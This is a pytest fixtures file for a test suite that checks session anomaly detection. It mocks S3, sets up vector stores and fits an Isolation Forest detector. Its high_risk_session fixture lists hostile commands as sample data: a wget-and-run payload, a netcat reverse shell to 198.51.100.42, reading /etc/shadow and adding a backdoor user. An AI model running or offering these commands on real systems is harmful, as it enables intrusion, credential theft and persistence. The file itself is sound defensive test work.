"""
Shared pytest fixtures for the session-behavior-analysis-qa test suite.

Fixture scopes:
- session_scope: normal_sessions, anomalous_sessions — loaded once per test session
- function_scope: s3_client, vector_store — re-created per test to avoid state leakage
- function_scope: fitted_detector — fresh model per test

Moto's mock_aws is activated as a context manager inside s3_client so the mock
boundary is explicit and does not bleed into non-S3 tests.
"""

import json
import os
import uuid
import pytest
from moto import mock_aws

from src.ingestion.s3_client import S3SessionClient
from src.vector_store.chroma_client import SessionVectorStore
from src.pipeline.anomaly_detector import SessionAnomalyDetector
from src.observability.tracer import PipelineTracer
from tests.utils import HashEmbeddingFunction

TEST_BUCKET = "session-analysis-test"
DATA_DIR = os.path.join(os.path.dirname(__file__), "..", "data", "sample_sessions")


# ---------------------------------------------------------------------------
# Raw session data
# ---------------------------------------------------------------------------

@pytest.fixture(scope="session")
def normal_sessions():
    path = os.path.join(DATA_DIR, "normal_sessions.json")
    with open(path) as f:
        return json.load(f)


@pytest.fixture(scope="session")
def anomalous_sessions():
    path = os.path.join(DATA_DIR, "anomalous_sessions.json")
    with open(path) as f:
        return json.load(f)


@pytest.fixture(scope="session")
def all_sessions(normal_sessions, anomalous_sessions):
    return normal_sessions + anomalous_sessions


# ---------------------------------------------------------------------------
# Inline edge-case sessions (not from disk — deterministic minimal fixtures)
# ---------------------------------------------------------------------------

@pytest.fixture
def minimal_session():
    return {
        "session_id": "min-001",
        "user_id": "user@test.io",
        "role": "read_only",
        "timestamp": "2025-01-01T00:00:00Z",
        "duration_seconds": 60,
        "commands": ["ls"],
        "files_accessed": [],
        "bytes_transferred": 512,
        "destination_ip": "10.0.0.1",
        "privilege_escalations": 0,
        "failed_auth_attempts": 0,
        "label": "normal",
    }


@pytest.fixture
def high_risk_session():
    """A session that should reliably be flagged as anomalous by any reasonable model."""
    return {
        "session_id": "hr-001",
        "user_id": "attacker@evil.io",
        "role": "read_only",
        "timestamp": "2025-01-02T03:00:00Z",
        "duration_seconds": 3600,
        "commands": [
            "wget http://198.51.100.42/payload.sh",
            "chmod +x payload.sh",
            "bash payload.sh",
            "nc -e /bin/bash 198.51.100.42 4444",
            "cat /etc/shadow",
            "crontab -e",
            "useradd backdoor",
        ],
        "files_accessed": ["/etc/shadow", "/etc/passwd", "/.ssh/authorized_keys"],
        "bytes_transferred": 52428800,
        "destination_ip": "198.51.100.42",
        "privilege_escalations": 5,
        "failed_auth_attempts": 10,
        "label": "anomalous",
    }


@pytest.fixture
def invalid_sessions():
    """Sessions that should fail validation at the ingestion layer."""
    return [
        # Missing required field
        {"user_id": "x@y.io", "role": "admin"},
        # Negative duration
        {
            "session_id": "bad-001",
            "user_id": "x@y.io",
            "role": "admin",
            "timestamp": "2025-01-01T00:00:00Z",
            "duration_seconds": -10,
            "commands": [],
            "files_accessed": [],
            "bytes_transferred": 0,
            "destination_ip": "10.0.0.1",
            "privilege_escalations": 0,
            "failed_auth_attempts": 0,
        },
        # commands is not a list
        {
            "session_id": "bad-002",
            "user_id": "x@y.io",
            "role": "admin",
            "timestamp": "2025-01-01T00:00:00Z",
            "duration_seconds": 60,
            "commands": "ls -la",
            "files_accessed": [],
            "bytes_transferred": 0,
            "destination_ip": "10.0.0.1",
            "privilege_escalations": 0,
            "failed_auth_attempts": 0,
        },
    ]


# ---------------------------------------------------------------------------
# Infrastructure fixtures
# ---------------------------------------------------------------------------

@pytest.fixture
def s3_client():
    """Moto-backed S3 client. Each test gets a fresh, isolated bucket."""
    with mock_aws():
        client = S3SessionClient(bucket_name=TEST_BUCKET, region="us-east-1")
        client.ensure_bucket()
        yield client


@pytest.fixture
def embed_fn():
    """Deterministic hash-based embedding function — no ONNX/CoreML required."""
    return HashEmbeddingFunction()


@pytest.fixture
def vector_store(embed_fn):
    """Ephemeral in-memory ChromaDB collection. Isolated per test via unique name."""
    name = f"test_{uuid.uuid4().hex}"
    return SessionVectorStore(collection_name=name, embedding_function=embed_fn)


@pytest.fixture
def populated_vector_store(vector_store, all_sessions):
    """Vector store pre-loaded with all normal + anomalous sessions."""
    vector_store.upsert(all_sessions)
    return vector_store


@pytest.fixture
def fitted_detector(all_sessions):
    """Isolation Forest fitted on the full dataset (normal + anomalous)."""
    detector = SessionAnomalyDetector(contamination=0.35, random_state=42)
    detector.fit(all_sessions)
    return detector


@pytest.fixture
def tracer():
    """Fresh PipelineTracer with LangSmith disabled (no API key in env)."""
    t = PipelineTracer(project_name="test-project")
    t._langsmith_enabled = False
    return t
